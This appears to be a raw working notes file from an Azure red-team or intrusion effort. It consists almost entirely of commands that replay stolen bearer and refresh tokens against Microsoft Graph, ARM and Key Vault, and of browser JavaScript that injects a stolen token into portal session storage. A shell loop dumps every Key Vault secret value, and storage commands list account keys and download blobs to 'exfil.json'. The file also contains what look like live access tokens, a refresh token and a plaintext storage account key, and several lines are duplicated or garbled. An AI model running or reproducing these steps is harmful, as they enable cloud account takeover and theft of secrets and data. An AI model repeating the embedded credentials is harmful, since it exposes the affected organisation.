`# Set the stolen token as a variable`
`export TOKEN="[Paste_Your_Full_JWT_Token_Here]"`

`# 1. Bypass MFA to read user profile (MS Graph)`
`curl -H "Authorization: Bearer $TOKEN" "https://graph.microsoft.com/v1.0/me"`

`# 2. Bypass MFA to list Azure Resources (ARM API)`
`# Note: This only works if the 'aud' in your token is https://management.azure.com/`
`curl -H "Authorization: Bearer $TOKEN" "https://management.azure.com/subscriptions?api-version=2020-01-01"`


***
Error
` curl -H "Authorization: Bearer $TOKEN222" "https://graph.microsoft.com/v1.0/me"`
`{"error":{"code":"InvalidAuthenticationToken","message":"Access token validation failure. Invalid audience.","innerError":{"date":"2026-03-19T19:33:05","request-id":"ee06db6d-12fc-4a47-9e6b-a487d7dec259","client-request-id":"ee06db6d-12fc-4a47-9e6b-a487d7dec259"}}}   `


`curl -H "Authorization: Bearer $TOKEN222" "https://management.azure.com/subscriptions?api-version=2020-01-01"`
`{"error":{"code":"InvalidAuthenticationTokenAudience","message":"The access token has been obtained for wrong audience or resource 'c44b4083-3bb0-49c1-b47d-974e53cbdf3c'. It should exactly match with one of the allowed audiences 'https://management.core.windows.net/','https://management.core.windows.net','https://management.azure.com/','https://management.azure.com'."}}   `





``curl -H "Authorization: Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1" "https://graph.windows.net/e4321996-61ac-463c-bb1f-7f5828bd3f36/directoryRoles?api-version=1.6"``

<img width="1151" height="488" alt="image" src="https://github.com/user-attachments/assets/8c724b1c-2039-4b8b-bec4-996c5d68f25f" />
<img width="1151" height="488" alt="image" src="https://github.com/user-attachments/assets/8c724b1c-2039-4b8b-bec4-996c5d68f25f" />
<img width="1151" height="488" alt="image" src="https://github.com/user-attachments/assets/8c724b1c-2039-4b8b-bec4-996c5d68f25f" />
curl -H "Authorization: Bearer $NEW_TOKEN" "https://management.azure.com/subscriptions?api-version=2020-01-01"    

`curl -H "Authorization: Bearer $TOKEN" \`
`"https://management.azure.com/subscriptions/YOUR_SUBSCRIPTION_ID/resourceGroups?api-version=2021-04-01"      `


`curl -H "Authorization: Bearer $TOKEN" \`
`"https://management.azure.com/subscriptions/YOUR_SUBSCRIPTION_ID/resources?\$filter=resourceType%20eq%20'Microsoft.KeyVault/vaults'&api-version=2021-04-01"`

  `curl -H "Authorization: Bearer $TOKEN222" \`
`"https://management.azure.com/subscriptions/YOUR_SUBSCRIPTION_ID/providers/Microsoft.Storage/storageAccounts?api-version=2021-09-01"`

                          
`curl -H "Authorization: Bearer $TOKEN222" \`
`"https://management.azure.com/subscriptions/YOUR_SUBSCRIPTION_ID/providers/Microsoft.Compute/virtualMachines?api-version=2021-07-01"`

`curl -H "Authorization: Bearer $TOKEN222" \`
`"https://management.azure.com/subscriptions/YOUR_SUBSCRIPTION_ID/providers/Microsoft.Web/sites?api-version=2021-03-01"`

`curl -H "Authorization: Bearer $TOKEN222" \`
`"https://management.azure.com/subscriptions/YOUR_SUBSCRIPTION_ID/providers/Microsoft.Network/networkSecurityGroups?api-version=2021-05-01"`

`curl -H "Authorization: Bearer $TOKEN222" \`
`"https://management.azure.com/subscriptions/SUBSCRIPTION_ID/providers/Microsoft.Authorization/roleAssignments?api-version=2015-07-01"`

`curl -H "Authorization: Bearer $TOKEN222" \`
`"https://management.azure.com/subscriptions/SUBSCRIPTION_ID/providers/Microsoft.ClassicCompute/virtualMachines?api-version=2016-04-01"`

`curl -H "Authorization: Bearer $TOKEN222" \`
`"https://management.azure.com/tenants?api-version=2020-01-01"`



# This swaps the Signup token for a Portal token
curl -X POST https://login.microsoftonline.com/common/oauth2/v2.0/token \
  -d "grant_type=refresh_token" \
  -d "client_id=c44b4083-3bb0-49c1-b47d-974e53cbdf3c" \
  -d "refresh_token=[PASTE_YOUR_REFRESH_TOKEN_HERE]" \
  -d "scope=https://management.core.windows.net//.default"

                                                                                                                                                                                       
// This tells the browser to use your stolen token instead of asking for a password
var token = "[PASTE_NEW_ACCESS__FROM_CURL]";
localStorage.setItem("x-ms-gateway-token", token);
sessionStorage.setItem("pa.token", token);
alert("Token Injected! Refresh the page.");
location.reload();

"1.ARcAlhky5KxhPEa7H39YKL0_NoNAS8SwO8FJtH2XTlPL3zwAAHMXAA.BQABAwEAAAADAOz_BQD0_0V2b1N0c0FydGlmYWN0cwIAAAAAAI0mPva9JKEumQjejbDjRgRvLk6bI2dYTTdwAlejsRA8lb6580sMU90I4Fzg_ApHvZOZynCcpt4LInGxjhgtBEzjZI1bTGyzwaESfGg4Hvf-4i242OMOeA5jQDd8N_szBdHcZlh3lQgVhqMc76dhacitlVdyKuTkKqk2lymoWc68_uBD1gFW-yUxnloN2BRN-H_sw8NzyE8MsrJLj3dcbuLvguZ-EFGewib8z-PMdU3hX4jOtgdEkSykU9p4agoXQ6Hj4YgQy9EDGEEXNi5WDRHERLQGniWJyOwHiY_tKX0dEjhe_PIPGqCWODz5EdjU2xfyxGX2WbJKx_Vp6ypRtJ22ZC_ykdI6o5a8owl0bc-gg_M9VR0orNyuCjwwtVauuQFdHeP9hrb1LOz_gM12bupzQ7td8CLk1GNkG_Kk9ierV_iWh6fa5svYFfUY-_L1u-qiWZse4lHwGoKzl54A3cTWB6O1wD4AfLCrzpSLEMYWkDKg6du6tMXKayTityQfhRtv10pLoQeglnss6j3VQtWooVCFxBfE",




// Replace [PASTE_] with the access_ you got from the Kali 'curl' command
var stolenToken = "[PASTE_";

// We are manually setting the 'Session' variables that Azure expects
window.localStorage.setItem("AzurePortal.UserToken", stolenToken);
window.sessionStorage.setItem("AzurePortal.UserToken", stolenToken);

// This forces the browser to refresh and check its storage
window.location.reload();


Error : "error":"invalid_request","error_description":"AADSTS9002327: Tokens issued for the 'Single-Page Application' client-type may only be redeemed via cross-origin requests. Trace ID: 3fd509c6-8010-4a52-a3a1-56a3a9770f00 Correlation ID: 6a46f12c-2383-4a72-ac40-67dbc9c4bd02 Timestamp: 2026-03-20 16:28:07Z","error_codes":[9002327],"timestamp":"2026-03-20 16:28:07Z","trace_id":"3fd509c6-8010-4a52-a3a1-56a3a9770f00","correlation_id":"6a46f12c-2383-4a72-ac40-67dbc9c4bd02"}  

echo "65794A...[PASTE_FULL_HEX_STRING]" | xxd -r -p



az account get-access-token --resource https://graph.windows.net --query accessToken -o tsv
eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiIsIng1dCI6IlFaZ045SHFOa0dORU00R2VLY3pEMDJQY1Z2NCIsImtpZCI6IlFaZ045SHFOa0dORU00R2VLY3pEMDJQY1Z2NCJ9.eyJhdWQiOiJodHRwczovL2dyYXBoLndpbmH7pBy4hD_oNjEyXL0qJXZlfkrnPgzYRKFvPiuijNdg-POuSgo9jchzlFSpS-Su4_5PNMzebE7Y9kYh5r4iDOVe1XKQaz account get-access-token --resource https://graph.windows.net --query accessToken -o tsv
eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiIsIng1dCI6IlFaZ045SHFOa0dORU00R2VLY3pEMDJQY1Z2NCIsImtpZCI6IlFaZ045SHFOa0dORU00R2VLY3pEMDJQY1Z2NCJ9.eyJhdWQiOiJodHRwczovL2dyYXBoLndKQ




`{
    "token_type": "Bearer",
    "scope": "01fc33a7-78ba-4d2f-a4b7-768e336e890e/user_impersonation 01fc33a7-78ba-4d2f-a4b7-768e336e890e/.default",
    "expires_in": 4100,
    "ext_expires_in": 4100,
    "access_token": "eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiIsIng1dCI6IlFaZ045SHFOa0dORU00R2VLY3pEMDJQY1Z2NCIsImtpZCI6IlFaZ045SHFOa0dORU00R2VLY3pEMDJQY1Z2NCJ9.eyJhdWQiOiIwMWZjMzNhNy03OGJhLTRkMmYtV8w",
    "refresh_token": "1.ARcAlhky5KxhPEa7H39YKL0_NJpZs8Zhe5l-PP1-HGp4Kv7cpPuLZ4SIMeqVsvC20Bnwd6TuJu0icDqh5H8xZqcaEdNCd2whH4Rc",
    "refresh_token_expires_in": 86395,
    "id_token": "eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiIsImtpZCI6IlFaZ045SHFOa0dORU00R2VLY3pEmMWEtOTFkNy0yYzQ1ZWNkOGRhYzgiLCJpc3MiOiJodHRwczovL2xvZ2luLm1pY3Jvc29mdG9ubGluGmUIxrsNyGxO4MFK9vun0UcRfp3utrZy9SGUP18mjlkHDaCo-Ae_wfuvmwG_P3xAr_XwBio7kDErJEkvImyLcw",
    "client_info": "eyJ1aWQiOiIzYTZmZjc0Ni1jNzEwLTQ5MWEtOTFlMS03OWUyMYy00NjNjLWJiMWYtN2Y1ODI4YmQzZjM2In0"
}`



______________________________________________________________________________________


export DIRECT_KEY=O53Dz57rq7sQxzRdKj/s6SVoD6pZX6YnQtd6GfNjWiydk3Vw4b9W9DAh/6w6h+VChRAIdX3SOF91+AStXx+DRA==



az storage container list --account-name vzitnpk20vegzsa --account-key %DIRECT_KEY% -o table
Name                                         Lease Status    Last Modified
-------------------------------------------  --------------  -------------------------
insights-logs-flowlogflowevent                               2025-11-03T18:47:21+00:00
insights-logs-networksecuritygroupflowevent                  2025-02-25T15:56:02+00:00


az storage blob list --container-name insights-logs-flowlogflowevent --account-name vzitnpk20vegzsa --account-key %DIRECT_KEY% -o table

`az storage blob list \`
  `--account-name vzitnpk20vegzsa \`
  `--account-key "$DIRECT_KEY" \`
  `--container-name insights-logs-flowlogflowevent \`
  `--query "[].{BlobPath:name, Size:properties.contentLength, LastModified:properties.lastModified}" \`
  `-o table`


``az storage blob download \``
  ``--account-name vzitnpk20vegzsa \``
  ``--account-key "$DIRECT_KEY" \``
  ``--container-name insights-logs-flowlogflowevent \``
  ``--name "flowLogResourceID=/CBB7F067-23BA-4247-B995-6E6848E0EEC3_NETWORKWATCHERRG/NETWORKWATCHER_EASTUS2_VZ-IT-NP-K20V-DEV-EASTUS2-VNET-FLOWLOG/y=2026/m=01/d=07/h=14/m=00/macAddress=6045BD7CC54E/PT1H.json" \``
  ``--file exfil_evidence.json`



`az storage blob download --account-name vzitnpk20vegzsa --account-key $DIRECT_KEY$ --container-name insights-logs-flowlogflowevent --name "flowLogResourceID=/CBB7F067-23BA-4247-B995-6E6848E0EEC3_NETWORKWATCHERRG/NETWORKWATCHER_EASTUS2_VZ-IT-NP-K20V-DEV-EASTUS2-VNET-FLOWLOG/y=2026/m=04/d=08/h=07/m=00/macAddress=000D3A02D3E9/PT1H.json" --file exfil.json`


<img width="543" height="185" alt="image" src="https://github.com/user-attachments/assets/faecc9d8-4cef-44eb-9bcf-53cce480fb52" />

<img width="1400" height="320" alt="image" src="https://github.com/user-attachments/assets/dea4a829-c015-4d9a-87ba-98108732a06e" />

<img width="1868" height="807" alt="image" src="https://github.com/user-attachments/assets/8a44223e-cc0c-4757-8395-b4f4f3dd4a1d" />

<img width="907" height="885" alt="image" src="https://github.com/user-attachments/assets/47f7cdac-f72d-4be0-b833-3876cc191d4d" />

-----------------------------------
04/14/2026 01:07 PM

`eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiIsIng1dCI6IlUxc1g4WUZIUzdaNlZsN1ZITEl6VGVqYnZqMCIsImtpZCI6IlUxc1g4WUZIUzdaNlZsN1ZITEl6VGVqYnZqMCJ9.eyJhdWQiOiJjZmE4YjMzOS04MmEyLTQ3MWEtYTNjOS0wZmMwYmU3YTQwOTMiLCJpc3MiOiJodHRwczovL3N0cy53aW5kb3dzLm5ldC9lNDMyMTk5Ni02MWFjLTQ2M2MtYmIxZi03ZjU4MjhiZDNmMzYvIiwiaWF0IjoxNzc2MTUxNTc2LCJuYmYiOjE3NzYxNTE1NzYsImV4cCI6MTc3NjIzODI3NiwiYWlvIjoiQVNRQTIvOGJBQUFBYXBoampBM3lxcCt0ZTdIUHhJTDZzNTdTM0VIa3lVZzF3ZlQvTHgzSThmZz0iLCJhcHBpZCI6IjVlZDdlNDc5LTU4NmUtNGM2My1hYjRiLTFiZTFiZDAyMTk2NCIsImFwcGlkYWNyIjoiMiIsImdyb3VwcyI6WyIzNzc5OGYxZC1hMjQxLTQwNjYtODU2Yi04ZjllNTZhZGJmN2YiXSwiaWRwIjoiaHR0cHM6Ly9zdHMud2luZG93cy5uZXQvZTQzMjE5OTYtNjFhYy00NjNjLWJiMWYtN2Y1ODI4YmQzZjM2LyIsImlkdHlwIjoiYXBwIiwib2lkIjoiOTVlOTYzNjYtZTQ2MC00NzYxLWFjODktNTBmMTczZGQwOTJiIiwicmgiOiIxLkFCY0FsaGt5NUt4aFBFYTdIMzlZS0wwX05qbXpxTS1pZ2hwSG84a1B3TDU2UUpNQUFBQVhBQS4iLCJzdWIiOiI5NWU5NjM2Ni1lNDYwLTQ3NjEtYWM4OS01MGYxNzNkZDA5MmIiLCJ0aWQiOiJlNDMyMTk5Ni02MWFjLTQ2M2MtYmIxZi03ZjU4MjhiZDNmMzYiLCJ1dGkiOiJfMVkxVVhxaDhVMkljN1RWLWpxNEFRIiwidmVyIjoiMS4wIiwieG1zX2FjdF9mY3QiOiIzIDkiLCJ4bXNfYXpfcmlkIjoiL3N1YnNjcmlwdGlvbnMvY2JiN2YwNjctMjNiYS00MjQ3LWI5OTUtNmU2ODQ4ZTBlZWMzL3Jlc291cmNlZ3JvdXBzL3Z6LWl0LW5wLWsyMHYtZGV2LXJlZHRlYW0vcHJvdmlkZXJzL01pY3Jvc29mdC5Db21wdXRlL3ZpcnR1YWxNYWNoaW5lcy8wMWsyMHZwZW50c3R2bTMiLCJ4bXNfZnRkIjoiRFVKS1lxMGFJdHoxOVAxdWhCdWVBYUxLWC1MR2t4SGN3ZVdJaDdabUk0QUJkWE5sWVhOME1pMWtjMjF6IiwieG1zX2lkcmVsIjoiNyAzMiIsInhtc19taXJpZCI6Ii9zdWJzY3JpcHRpb25zL2NiYjdmMDY3LTIzYmEtNDI0Ny1iOTk1LTZlNjg0OGUwZWVjMy9yZXNvdXJjZWdyb3Vwcy92ei1pdC1ucC1rMjB2LWRldi1lYXN0dXMyLWFwcC1yZy9wcm92aWRlcnMvTWljcm9zb2Z0Lk1hbmFnZWRJZGVudGl0eS91c2VyQXNzaWduZWRJZGVudGl0aWVzL3Z6aXRucGsyMHZkZXZlbWkiLCJ4bXNfcmQiOiIwLjQyTGxZQkppRkJjUzRlQVVFZ2pMMFg3TUhyclVaNWtqb3lKRHlrdG1JUkVPYmlHQldFXzd3NlYzVmkxeTIydC01cFhVN0JjQSIsInhtc19zdWJfZmN0IjoiOSAzIn0.lf2CKYcUv70ii8yj1pbzgLxzF9TXeIjDdb-cj-kGmExECcX0kXMNJpAIvR5fSQir6KarjU5K-3ErkbJEjl99n8GI_5ystElkC6Az5Ahb_9581H1XWLy5pvTvsXORnfPukxdGb_p0w5NdxFBlfywkIDlNFPjumm1PhbDg0ZKKPVX0AoQunPctC3x_p38EiqHAPnEmD4TNGlPLti_nqoYn-LdEJIeeHOKze3CRhFbU3SBDquTSrJvj6WCQPRMOoTrthu1GR858C5pPFl325ClpoEoMwRuSjGCoBg6fphmr4-Dms_tokfPfu2SW0065KFzhTObL-xJ371fnJoX3QOu2-Q`


`SECRETS=$(curl -s -H "Authorization: Bearer $KV_TOKEN2" "https://vz-it-np-k20v-e-kv.vault.azure.net/secrets?api-version=7.4" | jq -r '.value[].id' | awk awk -F'/' '{print $NF}')`
                                                                                                                                                             
`┌──(shajith002㉿sacapjhiva002)-[~/Desktop/azure-redteam]`
`└─$ for forRET in $SECRETS; do; do`
    `VALUE=$(curl -s -H "Authorization: Bearer $KV_TOKEN2" "https://vz-it-np-k20v-e-kv.vault.azure.net/secrets/$SECRET?api-version=7.4" | jq -r '.value')`
    `echo "Secret: $SECRET | Value: $VALUE"`
`SECRETS=$(curl -s -H "Authorization: Bearer $KV_TOKEN2" "https://vz-it-np-k20v-e-kv.vault.azure.net/secrets?api-version=7.4" | jq -r '.value[].id' | awk -F'/' '{print $NF}')`


# 1. Get all secret IDs, clean them to get just the names
SECRETS=$(curl -s -H "Authorization: Bearer $KV_TOKEN2" "https://vz-it-np-k20v-e-kv.vault.azure.net/secrets?api-version=7.4" | jq -r '.value[].id' | awk -F'/' '{print $NF}')

# 2. Loop through and print Name + Value
`for S in $SECRETS; do`
    `VAL=$(curl -s -H "Authorization: Bearer $KV_TOKEN2" "https://vz-it-np-k20v-e-kv.vault.azure.net/secrets/$S?api-version=7.4" | jq -r '.value')`
    `echo "SECRET: $S | VALUE: $VAL"`
`done`



`for S in $SECRETS; do`
    `VAL=$(curl -s -H "Authorization: Bearer $KV_TOKEN2" "https://vz-it-np-k20v-e-kv.vault.azure.net/secrets/$S?api-version=7.4" | jq -r '.value')`
    `echo "SECRET: $S | VALUE: $VAL"`
`done`


_________
____________________



az account get-access-token --resource https://vault.azure.net --query "accessToken" -o tsv
`eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiIsIng1dCI6IlUxc1g4WUZIUzdaNlZsN1ZITEl6VGVqYnZqMCIsImtpZCI6IlUxc1g4WUZIUzdaNlZsN1ZITEl6VGVqYnZqMCJ9.eyJhdWQiOiJjZmE4YjMzOS04MmEyLTQ3MWEtYTNjOS0wZmMwYmU3YTQwOTMiLCJpc3MiOiJodHRwczovL3N0cy53aW5kb3dzLm5ldC9lNDMyMTk5Ni02MWFjLTQ2M2MtYmIxZi03ZjU4MjhiZDNmMzYvIiwiaWF0IjoxNzc2Njg4NzEzLCJuYmYiOjE3NzY2ODg3MTMsImV4cCI6MTc3Njc3NTQxMywiYWlvIjoiazJaZ1lCQi90YlRnV2JyRW9tKzZMOFVNc3dPcTJBNC9jdWRiYzl6dWR0bWhpQ21OSGZjQSIsImFwcGlkIjoiMmIzN2M2YmMtYTQ2ZC00Mjk0LWI1OTAtMmE5NTU3ZWQwNTEyIiwiYXBwaWRhY3IiOiIyIiwiZ3JvdXBzIjpbIjM3Nzk4ZjFkLWEyNDEtNDA2Ni04NTZiLThmOWU1NmFkYmY3ZiJdLCJpZHAiOiJodHRwczovL3N0cy53aW5kb3dzLm5ldC9lNDMyMTk5Ni02MWFjLTQ2M2MtYmIxZi03ZjU4MjhiZDNmMzYvIiwiaWR0eXAiOiJhcHAiLCJvaWQiOiIxNGNiZDY0Yy02ZWM4LTRmMGEtODU4ZC1kMjc0ZDdmMDFiMmYiLCJyaCI6IjEuQVJjQWxoa3k1S3hoUEVhN0gzOVlLTDBfTmptenFNLWlnaHBIbzhrUHdMNTZRSk1BQUFBWEFBLiIsInN1YiI6IjE0Y2JkNjRjLTZlYzgtNGYwYS04NThkLWQyNzRkN2YwMWIyZiIsInRpZCI6ImU0MzIxOTk2LTYxYWMtNDYzYy1iYjFmLTdmNTgyOGJkM2YzNiIsInV0aSI6IlU4eTJ5Tk1sbzBTZHhnZTNlV2MzQUEiLCJ2ZXIiOiIxLjAiLCJ4bXNfYWN0X2ZjdCI6IjkgMyIsInhtc19hel9yaWQiOiIvc3Vic2NyaXB0aW9ucy9jYmI3ZjA2Ny0yM2JhLTQyNDctYjk5NS02ZTY4NDhlMGVlYzMvcmVzb3VyY2Vncm91cHMvdnotaXQtbnAtazIwdi1kZXYtcmVkdGVhbS9wcm92aWRlcnMvTWljcm9zb2Z0LkNvbXB1dGUvdmlydHVhbE1hY2hpbmVzLzAxazIwdnBlbnRzdHZtMyIsInhtc19mdGQiOiJSYm5IS3NWMmFoSWVVMC1OeWhDTF9kYXJHUWR2RFVLUHlqNVBzZ1VHVERnQmRYTmxZWE4wTWkxa2MyMXoiLCJ4bXNfaWRyZWwiOiI3IDgiLCJ4bXNfbWlyaWQiOiIvc3Vic2NyaXB0aW9ucy9jYmI3ZjA2Ny0yM2JhLTQyNDctYjk5NS02ZTY4NDhlMGVlYzMvcmVzb3VyY2Vncm91cHMvdnotaXQtbnAtazIwdi1kZXYtd2VzdHVzMi1hcHAtcmcvcHJvdmlkZXJzL01pY3Jvc29mdC5NYW5hZ2VkSWRlbnRpdHkvdXNlckFzc2lnbmVkSWRlbnRpdGllcy92eml0bnBrMjB2ZGV2d21pIiwieG1zX3JkIjoiMC40MkxsWUJKaUZCY1M0ZUFVRWdqTDBYN01IcnJVWjVram95SkR5a3RtSVJFT2JpR0J0TVpqRl9yWXMxZzM1NnFXcEhfNmR3UUEiLCJ4bXNfc3ViX2ZjdCI6IjkgMyJ9.PP9ovAdvYqiugDHmzOEfdODdBcsKC9FAMATukdvJcfOEYVXkdNDQEZWDMzKTcaC0l6fVzKghfTfXdk6x4mOk5EyCXyKTqSeLqzLeYIHotcOrImM5wBqgSgu1ImgZy-KMBf7PI68MQq-3cqxD2BjywIe8IUNFvOsY54u6FLG556JhpdqUwlS2bWETIGPzNp3oT6VAtqpDQ9PIb1a69bNwjcu6acJqwG8RN4eFqaDLERCOc0YYtST9c8jTQQZq-LNlx77kKZD1HpPbW8o6u_pmTkGGzlvmoIZ-AgxRc9jtzdUw6bUIOHUyF8JElobvHRXX5_8Mub0KdX8S54I7pl_QDg`


az account get-access-token --resource https://management.azure.com/
{
  "accessToken": "`eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiIsIng1dCI6IlUxc1g4WUZIUzdaNlZsN1ZITEl6VGVqYnZqMCIsImtpZCI6IlUxc1g4WUZIUzdaNlZsN1ZITEl6VGVqYnZqMCJ9.eyJhdWQiOiJodHRwczovL21hbmFnZW1lbnQuYXp1cmUuY29tLyIsImlzcyI6Imh0dHBzOi8vc3RzLndpbmRvd3MubmV0L2U0MzIxOTk2LTYxYWMtNDYzYy1iYjFmLTdmNTgyOGJkM2YzNi8iLCJpYXQiOjE3NzY2ODg4MTAsIm5iZiI6MTc3NjY4ODgxMCwiZXhwIjoxNzc2Nzc1NTEwLCJhaW8iOiJBV1FBbS84YkFBQUFQSUVtaDFXN2NjaEl4K094bm5hTDRaTGNWeUZoRGxwcXVNcFU0RU5CelF0cUhXd3JMNUNtRUZDdkQ1bmdZMGhJbHloeGpmbzh6bmc1bXkvK013QnpXaGd1ek5RbStKYThqMHZsNmN3MHVGVnBpL3IzZEpScWZ0ZUozaC9XNlo4QyIsImFwcGlkIjoiMmIzN2M2YmMtYTQ2ZC00Mjk0LWI1OTAtMmE5NTU3ZWQwNTEyIiwiYXBwaWRhY3IiOiIyIiwiZ3JvdXBzIjpbIjM3Nzk4ZjFkLWEyNDEtNDA2Ni04NTZiLThmOWU1NmFkYmY3ZiJdLCJpZHAiOiJodHRwczovL3N0cy53aW5kb3dzLm5ldC9lNDMyMTk5Ni02MWFjLTQ2M2MtYmIxZi03ZjU4MjhiZDNmMzYvIiwiaWR0eXAiOiJhcHAiLCJvaWQiOiIxNGNiZDY0Yy02ZWM4LTRmMGEtODU4ZC1kMjc0ZDdmMDFiMmYiLCJyaCI6IjEuQVJjQWxoa3k1S3hoUEVhN0gzOVlLTDBfTmtaSWYza0F1dGRQdWtQYXdmajJNQk1BQUFBWEFBLiIsInN1YiI6IjE0Y2JkNjRjLTZlYzgtNGYwYS04NThkLWQyNzRkN2YwMWIyZiIsInRpZCI6ImU0MzIxOTk2LTYxYWMtNDYzYy1iYjFmLTdmNTgyOGJkM2YzNiIsInV0aSI6IjQ0X1FlRE5CS1UtY3NmZ0MzRjVEQUEiLCJ2ZXIiOiIxLjAiLCJ3aWRzIjpbIjg4ZDhlM2UzLThmNTUtNGExZS05NTNhLTliOTg5OGI4ODc2YiIsIjA5OTdhMWQwLTBkMWQtNGFjYi1iNDA4LWQ1Y2E3MzEyMWU5MCJdLCJ4bXNfYWN0X2ZjdCI6IjMgOSIsInhtc19hel9yaWQiOiIvc3Vic2NyaXB0aW9ucy9jYmI3ZjA2Ny0yM2JhLTQyNDctYjk5NS02ZTY4NDhlMGVlYzMvcmVzb3VyY2Vncm91cHMvdnotaXQtbnAtazIwdi1kZXYtcmVkdGVhbS9wcm92aWRlcnMvTWljcm9zb2Z0LkNvbXB1dGUvdmlydHVhbE1hY2hpbmVzLzAxazIwdnBlbnRzdHZtMyIsInhtc19mdGQiOiJzRkxWem4wNmJ3Y3RPVW1DMHUwNTR3ODZWMnY1ME1vUTFkcTRQb3ZYTHAwQmRYTmxZWE4wTWkxa2MyMXoiLCJ4bXNfaWRyZWwiOiI3IDMyIiwieG1zX21pcmlkIjoiL3N1YnNjcmlwdGlvbnMvY2JiN2YwNjctMjNiYS00MjQ3LWI5OTUtNmU2ODQ4ZTBlZWMzL3Jlc291cmNlZ3JvdXBzL3Z6LWl0LW5wLWsyMHYtZGV2LXdlc3R1czItYXBwLXJnL3Byb3ZpZGVycy9NaWNyb3NvZnQuTWFuYWdlZElkZW50aXR5L3VzZXJBc3NpZ25lZElkZW50aXRpZXMvdnppdG5wazIwdmRldndtaSIsInhtc19yZCI6IjAuQVVrQXR2OEtCUWdDRWdFWEVoUUlDUklReWF0RGFYWk9Wa21OdVZBclZwT19oeElVQ0FnU0VFWklmM2tBdXRkUHVrUGF3ZmoyTUJNU0ZBZ0xFaERqWjIxU0VhR0F4aXRaS0twSGdLYTYiLCJ4bXNfc3ViX2ZjdCI6IjkgMyIsInhtc190Y2R0IjoiMTQ0NjI1NzY2MSJ9.bXcEtNUyqdGwNFdQWfjFf6LWi5xYLh1j1hOHO8EUegMyGH2I7BgRW-502G9942q7piaSMR01gGqCavia3D79ZT6-5dkUW7rd7oVmyZd2pxhOeTrSUal8hfJ8N1WDc2kfQ1h2Y4Qk5zuOsZKsWhE3VfhuCVU6Dipj2Pf6rXsomDF_Fw4UPJvryMiXFDOITyuEtADOawFMufDnN-xPphyJDPcUBee6FiV3m8XF9-wwtNYX7Gi1mWwRBzQN4M1mDUhp_uzWGLOOl2nmm9PygaK7TqBSa5r66Z4yyeqW3QxMklTvTJVLmUskMqyJDpheidduW0K3ABxWdsFtpMACBekKig`",
 
}

`az identity list --query "[].{Name:name, Id:id}" -o table`
`az storage account list --resource-group vz-it-np-k20v-dev-eastus2-storage-rg --query "[].name" -o tsv`
`az storage account list --resource-group vz-it-np-k20v-dev-westus2-app-rg --query "[].name" -o tsv`
`az storage container list --account-name vzitnpk20vegzsaapp --auth-mode login --query "[].name" -o tsv`
`az storage container list --account-name vzitnpk20vegzsarsv --auth-mode login --query "[].name" -o tsv`
`az storage container list --account-name vzitnpk20vwgzsa --auth-mode login --query "[].name" -o tsv`
`az keyvault list --output table`
`az storage account list --output table`
`az keyvault secret list --vault-name vz-it-np-k20v-e-kv --output table`
`az keyvault secret show --name K20V-SAS --vault-name  vz-it-np-k20v-e-kv --query value`
`az keyvault secret show --name 8a032c71-9a45-4e67-865d-6a07a247b404-alsheik1968573825aoai --vault-name  vz-it-np-k20v-e-kv --query value`
`az storage account keys list --account-name vzitnpk20vegzsa --resource-group  vz-it-np-k20v-dev-eastus2-app-rg`
`set DIRECT_KEY=O53Dz57rq7sQxzRdKj/s6SVoD6pZX6YnQtd6GfNjWiydk3Vw4b9W9DAh/6w6h+VChRAIdX3SOF91+AStXx+DRA==`
`az storage container list --account-name vzitnpk20vegzsa --account-key %DIRECT_KEY% -o table`
`az identity list --query "[].{Name:name, Id:id}" -o table`
`az storage account list --resource-group vz-it-np-k20v-dev-eastus2-storage-rg --query "[].name" -o tsv`
`az storage account list --resource-group vz-it-np-k20v-dev-westus2-app-rg --query "[].name" -o tsv`
`az storage container list --account-name vzitnpk20vegzsaapp --auth-mode login --query "[].name" -o tsv`
`az storage container list --account-name vzitnpk20vegzsarsv --auth-mode login --query "[].name" -o tsv`
`az storage container list --account-name vzitnpk20vwgzsa --auth-mode login --query "[].name" -o tsv`
`az keyvault list --output table`
`az storage account list --output table`
`az keyvault secret list --vault-name vz-it-np-k20v-e-kv --output table`
`az keyvault secret show --name K20V-SAS --vault-name  vz-it-np-k20v-e-kv --query value`
`az keyvault secret show --name 8a032c71-9a45-4e67-865d-6a07a247b404-alsheik1968573825aoai --vault-name  vz-it-np-k20v-e-kv --query value`
`az storage account keys list --account-name vzitnpk20vegzsa --resource-group  vz-it-np-k20v-dev-eastus2-app-rg`
`set DIRECT_KEY=O53Dz57rq7sQxzRdKj/s6SVoD6pZX6YnQtd6GfNjWiydk3Vw4b9W9DAh/6w6h+VChRAIdX3SOF91+AStXx+DRA==`
`az storage container list --account-name vzitnpk20vegzsa --account-key %DIRECT_KEY% -o table`
`az storage blob list --container-name insights-logs-flowlogflowevent --account-name vzitnpk20vegzsa --account-key %DIRECT_KEY% --container-name insights-logs-flowlogflowevent --query "[:10].{BlobPath:name, Size:properties.contentLength}" -o table`

`az storage blob list --container-name insights-logs-flowlogflowevent --account-name vzitnpk20vegzsa --account-key %DIRECT_KEY% --container-name insights-logs-flowlogflowevent --query "[:10].{BlobPath:name, Size:properties.contentLength}" -o table`



# ARM Token for Listing Resources
export ARM_TOKEN="<paste_arm_token_here>"

# Key Vault Token for Secrets
export KV_TOKEN="<paste_kv_token_here>"

# Subscription ID from POC
export SUB_ID="cbb7f067-23ba-4247-b995-6e6848e0eec3" [cite: 7, 32]

curl -s -X GET -H "Authorization: Bearer $ARM_TOKEN" \
"https://management.azure.com/subscriptions/$SUB_ID/providers/Microsoft.Compute/virtualMachines?api-version=2023-09-01" | jq

curl -s -X GET -H "Authorization: Bearer $ARM_TOKEN" \
"https://management.azure.com/subscriptions/$SUB_ID/providers/Microsoft.Storage/storageAccounts?api-version=2023-01-01" | jq

curl -s -X GET -H "Authorization: Bearer $ARM_TOKEN" \
"https://management.azure.com/subscriptions/$SUB_ID/providers/Microsoft.Authorization/roleAssignments?api-version=2022-04-01" | jq

curl -s -X GET -H "Authorization: Bearer $KV_TOKEN" \
"https://vz-it-np-k20v-e-kv.vault.azure.net/secrets?api-version=7.4" | jq

curl -s -X GET -H "Authorization: Bearer $KV_TOKEN" \
